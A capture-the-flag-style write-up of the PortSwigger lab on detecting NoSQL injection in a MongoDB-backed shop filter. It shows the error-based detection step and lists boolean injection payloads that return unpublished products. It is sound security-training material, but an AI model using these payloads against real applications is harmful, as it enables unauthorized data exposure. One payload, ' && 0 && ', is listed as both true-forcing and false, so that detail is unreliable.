---
title: "Detection of NoSQL Injection | PortSwigger"
description: >-
  Detection of NoSQL Injection notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Detection of NoSQL Injection

### Detecting NoSQL Injection

{% embed URL="https://portswigger.net/web-security/NoSQL-injection/lab-NoSQL-injection-detection" %}

**Lab objective**

This lab contains an e-commerce application whose category filter is based on a database **MongoDB (NoSQL)**. /
A NoSQL injection vulnerability allows you to display **unpublished products**.

The aim is to exploit this vulnerability in order to force the application to return all products, including those that should not be visible.

**Application Context**

* e-commerce page with one filter by category.
* Example of normal request

```bash
filter?category=Accessories
```

<figure><img src="../../.gitbook/assets/{B28E1DCE-F5D2-44B8-8329-FE95EBD43134}.png" alt=""><figcaption></figcaption></figure>

**Vulnerability identification**

When adding a **apostrophe** at the end of the `category` parameter, the server returns an internal error:

```bash
Internal Server Error
Command failed with error 139 (JSInterpreterFailure):
SyntaxError: unterminated string literal....
```

<figure><img src="../../.gitbook/assets/{18F37E07-0E38-462B-B0A8-401D5EE6FAC5}.png" alt=""><figcaption></figcaption></figure>

This error reveals several important elements:

* Backend uses **MongoDB**.
* User entries are interpreted in a **JavaScript** context on the database side.
* The application is vulnerable to ** NoSQL** injection.

**NoSQL Injection Exploitation**

The objective is to manipulate the condition used in the MongoDB request so that it is always true.

Examples of tested payloads:

```sql
' || 1==1 || '
' || true || '
' && 0 && '
```

These expressions force the condition to be true, which causes the display of ** all products** including those not published

<figure><img src="../../.gitbook/assets/{AECB5589-C050-4374-9143-82AA73B05DBC}.png" alt=""><figcaption></figcaption></figure>

#### Non-functional Payloads (for Comparison)

```sql
' && 0 && '
' || 1==2 || '
```

These conditions are assessed as false and do not return any products

<figure><img src="../../.gitbook/assets/{90BE3977-6929-43AB-82A1-425DB8A7C8DD}.png" alt=""><figcaption></figcaption></figure>
